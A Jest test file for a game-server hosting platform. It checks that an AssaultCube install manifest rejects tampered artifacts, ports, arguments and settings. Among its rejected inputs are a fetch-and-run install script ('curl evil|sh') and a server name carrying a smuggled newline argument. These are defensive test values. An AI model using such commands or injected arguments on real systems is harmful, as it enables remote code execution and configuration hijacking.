import raw from './fixtures/catalog-v2/assaultcube.json';
import { adaptRepositoryEgg } from '../catalog/egg-repository.adapter';
import { validateEggManifest } from '../egg-manifest.validator';
import {
  nativeArchiveRecipe,
  nativeArchiveEnvironment,
  nativeArchiveNetwork,
} from '@shared/types';
import { isServiceInstallPayloadV2 } from '@/modules/nodes/protocol/service-install-v2';
import { inferSystemEggTags } from '../catalog/egg-system-tags';
import { createServiceInstallSnapshotV2 } from '@/modules/jobs/service-install-snapshot';

describe('Reviewed native archive installation', () => {
  const recipe = nativeArchiveRecipe('tyravex.assaultcube.vanilla')!;
  function payload() {
    const manifest = adaptRepositoryEgg(raw);
    return {
      formatVersion: 2,
      serviceId: 'service-1',
      nodeId: 'node-1',
      jobId: 'job-1',
      egg: { id: 'egg-1', key: manifest.id, version: manifest.version },
      runtime: { image: manifest.runtime.image },
      resources: manifest.resources,
      catalog: {
        workingDirectory: '/app',
        install: manifest.catalog!.install,
        startup: manifest.catalog!.startup,
        profileId: null,
        runtimeVersion: null,
      },
      project: {
        kind: 'native-game',
        recipeId: 'assaultcube',
        hostPort: 32170,
        hostIp: '127.0.0.1',
        subdirectory: '.',
      },
      diskPolicy: 'MONITORED_STOP',
      variables: recipe.variables.map((v) => ({
        key: v.name,
        required: false,
      })),
    };
  }
  it('retains the archive installer, UDP pair and game tag without advertising SteamCMD', () => {
    const manifest = adaptRepositoryEgg(raw);
    expect(manifest.catalog!.install.mode).toBe('native-archive');
    expect(manifest.network).toEqual(nativeArchiveNetwork(recipe));
    const tags = inferSystemEggTags(manifest.id, manifest.name, manifest).map(
      (t) => t.id,
    );
    expect(tags).toEqual(
      expect.arrayContaining([
        'system:assaultcube',
        'system:game-server',
        'system:vanilla',
      ]),
    );
    expect(tags).not.toContain('system:steamcmd');
  });
  it.each([
    'url',
    'sha256',
    'bytes',
    'format',
    'maxEntries',
    'maxUnpackedBytes',
  ])('rejects catalog substitution of artifact %s', (field) => {
    const invalid = structuredClone(raw);
    Reflect.set(invalid.provisioning.artifact, field, 'untrusted');
    expect(() => adaptRepositoryEgg(invalid)).toThrow(
      'GAME_RECIPE_UNSUPPORTED',
    );
  });
  it('rejects arbitrary executable arguments, ports and install scripts', () => {
    for (const change of [
      (v: typeof raw) => {
        v.lifecycle.start.args.push('--unreviewed');
      },
      (v: typeof raw) => {
        v.network.ports[0].containerPort = 1234;
      },
      (v: typeof raw) => {
        Reflect.set(v.provisioning, 'script', 'curl evil|sh');
      },
      (v: typeof raw) => {
        v.source.kind = 'git';
      },
    ]) {
      const invalid = structuredClone(raw);
      change(invalid);
      expect(() => adaptRepositoryEgg(invalid)).toThrow(
        'GAME_RECIPE_UNSUPPORTED',
      );
    }
    const normalized = adaptRepositoryEgg(raw);
    normalized.network!.ports[1].hostOffset = 2;
    expect(() => validateEggManifest(normalized)).toThrow(
      'INVALID_EGG_NETWORK',
    );
  });
  it('defaults to LAN and requires a valid owner key before public discovery', () => {
    expect(nativeArchiveEnvironment(recipe, {}).LAN_ONLY).toBe('true');
    const invalidValues: Record<string, string>[] = [
      { LAN_ONLY: 'false' },
      { SERVER_KEY: 'secret' },
      { MAX_PLAYERS: '17' },
      { SERVER_NAME: 'name\n--port=1' },
      { UNKNOWN: 'value' },
    ];
    for (const values of invalidValues)
      expect(() => nativeArchiveEnvironment(recipe, values)).toThrow(
        'NATIVE_GAME_CONFIGURATION_INVALID',
      );
    expect(
      nativeArchiveEnvironment(recipe, {
        LAN_ONLY: 'false',
        SERVER_KEY: 'ab'.repeat(32),
      }).SERVER_KEY,
    ).toHaveLength(64);
  });
  it('validates a distinct artifact payload and rejects mixed installer fields and unreserved ports', () => {
    expect(isServiceInstallPayloadV2(payload())).toBe(true);
    for (const change of [
      (v: ReturnType<typeof payload>) => {
        v.project.recipeId = 'another';
      },
      (v: ReturnType<typeof payload>) => {
        v.project.hostPort = 65535;
      },
      (v: ReturnType<typeof payload>) => {
        v.catalog.startup.entrypoint = 'another';
      },
      (v: ReturnType<typeof payload>) => {
        Reflect.set(v.project, 'url', 'https://evil.invalid');
      },
      (v: ReturnType<typeof payload>) => {
        Reflect.set(v.project, 'appId', 90);
      },
      (v: ReturnType<typeof payload>) => {
        Reflect.set(v, 'network', [
          {
            name: 'game',
            protocol: 'udp',
            containerPort: 28763,
            hostPort: 12345,
          },
        ]);
      },
    ]) {
      const invalid = payload();
      change(invalid);
      expect(isServiceInstallPayloadV2(invalid)).toBe(false);
    }
  });
  it('creates a durable native snapshot without Git/files requirements or secret values', () => {
    const source = payload();
    const snapshot = createServiceInstallSnapshotV2(
      {
        id: 'service-1',
        nodeId: 'node-1',
        ...source.resources,
        eggConfiguration: {
          sourceType: 'FILES',
          profileId: null,
          runtimeVersion: null,
          environmentEncrypted: null,
          projectRepositoryUrl: null,
          projectRef: null,
          projectCommit: null,
          projectSubdirectory: null,
        },
      },
      source.egg,
      adaptRepositoryEgg(raw),
      {
        kind: 'native-game',
        recipeId: 'assaultcube',
        hostPort: 32170,
        subdirectory: '.',
      },
    );
    expect(snapshot.project).toMatchObject({
      kind: 'native-game',
      recipeId: 'assaultcube',
    });
    expect(snapshot).not.toHaveProperty('network');
    expect(JSON.stringify(snapshot)).not.toContain('repositoryUrl');
  });
});
